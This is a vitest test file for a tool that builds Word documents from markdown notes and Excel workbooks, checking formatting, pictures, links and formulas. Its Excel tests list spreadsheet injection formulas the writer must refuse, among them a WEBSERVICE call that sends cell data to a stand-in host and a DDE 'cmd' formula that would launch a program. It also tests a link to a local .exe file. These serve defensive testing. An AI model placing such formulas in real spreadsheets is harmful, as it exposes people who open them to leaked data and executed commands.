import { describe, expect, it } from 'vitest';
import type { NewSheet, OfficeReading } from '../../shared/office-files';
import { readZipEntries } from '../../shared/node/zip-entries';
import { placeholderDiagramPng } from '../../shared/drawing/png-drawing';
import { readOffice } from '../office-read/read-office';
import { xmlTree } from '../office-read/xml';
import { OfficeFiles } from './office-files';

const maker = new OfficeFiles();
const PNG = placeholderDiagramPng('<mxGraphModel/>');

/** The written file as Drey reads it, once every part of it is sound XML. */
function readBack(bytes: Uint8Array): OfficeReading {
  for (const { name, data } of readZipEntries(Buffer.from(bytes))) {
    if (/\.(?:xml|rels)$/.test(name)) {
      xmlTree(data.toString('utf8'));
    }
  }
  return readOffice(bytes, { chars: 100_000 });
}

const partOf = (bytes: Uint8Array, part: string): string => [...readZipEntries(Buffer.from(bytes))].find(({ name }) => name === part)!.data.toString('utf8');

async function word(markdown: string, picture: (address: string) => Uint8Array | null = () => null): Promise<{ text: string; left: readonly string[]; xml: string }> {
  const made = await maker.word({ markdown, title: 'A & B', picture: async (address) => picture(address) });
  const reading = readBack(made.bytes);
  expect(reading).toMatchObject({ kind: 'word', title: 'A & B' });
  return { text: (reading as { text: string }).text, left: made.left, xml: partOf(made.bytes, 'word/document.xml') };
}

describe('a new Word document', () => {
  it('holds what the note says: headings, lists, tables, links, footnotes and code', async () => {
    const note = [
      '---', 'title: x', '---', '# Offer', '', 'We pay **at once**, *or* ~~never~~ <b>now</b>[^1] at [the bank](https://bank.example/a?b=1&c=2).', '', '## Steps', '',
      '3. three', '4. four', '   - inside', '   - [x] done', '5. five', '', 'Then:', '', '1. anew', '', '| Item | Price |', '| --- | ---: |', '| Rent \\| cold | 1200 |', '',
      '> [!warning] Mind this', '> The end.', '', '```ts', 'if (a < b) {', '\treturn;', '}', '```', '', '[^1]: Within *ten* days.', '',
    ].join('\n');
    const { text, left } = await word(note);
    expect(text).toBe(
      [
        '# Offer', 'We pay **at once**, *or* ~~never~~ now[^1] at [the bank](https://bank.example/a?b=1&c=2).', '## Steps', '3. three\n4. four\n  - inside\n  - ☑ done\n5. five', 'Then:', '1. anew',
        '| **Item** | **Price** |\n| --- | --- |\n| Rent \\| cold | 1200 |', '**Mind this**', 'The end.', 'if (a < b) {  \nreturn;  \n}', '[^1]: Within *ten* days.',
      ].join('\n\n'),
    );
    expect(left).toEqual([]);
  });

  it('holds the pictures of the notes in their size, and says of each that is not in it why', async () => {
    const note = '![A boat|300](boat.png) ![](my%20scan.webp) ![](https://x.example/a.png) ![](gone.png)';
    const { text, left, xml } = await word(note, (address) => (address === 'boat.png' ? PNG : address.startsWith('my') ? Buffer.from(`RIFF0000WEBPVP8X${'\0'.repeat(20)}`) : null));
    expect(text).toContain('[picture: A boat]');
    expect(xml).toContain(`cx="${300 * 9525}"`);
    expect(left).toEqual([expect.stringMatching(/my scan\.webp is missing, only PNG/), expect.stringMatching(/a\.png is missing, for Drey fetches none/), expect.stringMatching(/gone\.png is missing, it could not be read/)]);
  });

  it('leads only to addresses of the web: a link into the notes or to a file stands as text, and that is said', async () => {
    const { text, left, xml } = await word('[[Plan|the plan]], [other](notes/a.md), [bad](file:///C:/x.exe), o\u0001k');
    expect(text).toBe('the plan, other, [bad](file:///C:/x.exe), ok');
    expect(xml).not.toContain('w:hyperlink');
    expect(left).toEqual(['links to other notes stand as plain text']);
  });
});

describe('a new Excel workbook', () => {
  const made = (sheets: readonly NewSheet[]): OfficeReading => {
    const file = maker.excel(sheets, 'T');
    if ('mistake' in file) {
      throw new Error(file.mistake);
    }
    return readBack(file.bytes);
  };

  it('has numbers, dates, texts and formulas as what they are', () => {
    const rows = [['Item', 'Price', 'Paid', 'Ok'], ['Rent <cold>', 1200.5, '2026-12-31', true], ['=no', -3, '2026-02-30', null], ["'=no", '=SUM(B2:B3)', '=IFS(B2>1,"a;b")', "='My sheet'!A1"]];
    const reading = made([{ name: 'Costs', rows, formats: ['', '#,##0.00 €'] }, { name: 'My sheet', rows: [['=stdev.s(1,2)', 5]] }].map((sheet) => ({ ...sheet, rows: sheet.rows.map((row) => row.map((cell) => (cell === '=no' ? 'no' : cell))) })));
    expect(reading).toMatchObject({
      sheets: [{ name: 'Costs' }, { name: 'My sheet' }],
      read: [
        {
          rows: [
            { text: 'A: Item | B: Price | C: Paid | D: Ok' },
            { text: 'A: Rent <cold> | B: 1200.50 € | C: 2026-12-31 | D: TRUE' },
            { text: 'A: no | B: -3.00 € | C: 2026-02-30' },
            { text: 'A: =no | B: (=SUM(B2:B3), not calculated yet) | C: (=_xlfn.IFS(B2>1,"a;b"), not calculated yet) | D: (=\'My sheet\'!A1, not calculated yet)' },
          ],
        },
        { rows: [{ text: 'A: (=_xlfn.STDEV.S(1,2), not calculated yet) | B: 5' }] },
      ],
    });
  });

  it.each([
    ['=WEBSERVICE("https://x.example/?q="&A1)', 'reaches out'],
    ['=_xlfn.IMAGE("https://x.example")', 'reaches out'],
    ["=cmd|'/c calc'!A0", 'another file or program'],
    ["='C:\\x\\[b.xlsx]S'!A1", 'no sheet'],
    ["='\\\\server\\share'!A1", 'no sheet'],
    ['=Other!A1', 'no sheet'],
    ['=SUM(A1:A2', 'parentheses'],
    ['=SUM(A1;A2)', 'commas'],
    ['=A1+', 'not complete'],
    ['="a', 'not closed'],
    ['=SORT(A1:A9)', 'SORT is not possible'],
  ])('writes no formula that leaves the file or that Excel cannot read: %s', (formula, why) => {
    expect(maker.excel([{ name: 'S', rows: [[formula]] }], 'T')).toEqual({ mistake: expect.stringContaining(why) });
  });

  it('writes no name or number format that Excel cannot read', () => {
    const mistake = (sheets: readonly NewSheet[]): unknown => maker.excel(sheets, 'T');
    expect(mistake([{ name: 'a/b', rows: [] }])).toEqual({ mistake: expect.stringContaining('name of a sheet') });
    expect(mistake([{ name: 'A', rows: [] }, { name: 'a', rows: [] }])).toEqual({ mistake: expect.stringContaining('two sheets') });
    expect(mistake([{ name: 'A', rows: [[1]], formats: ['0.00 EUR'] }])).toEqual({ mistake: expect.stringContaining('quotation marks') });
    for (const format of ['0.00 "EUR"', '#,##0.00 [$€-407]', '0%', 'dd.mm.yyyy', 'yyyy-mm-dd hh:mm:ss.000', '[h]:mm', '0.00E+00', '[Red]-0;General']) {
      expect(mistake([{ name: 'A', rows: [[1]], formats: [format] }])).toHaveProperty('bytes');
    }
  });
});
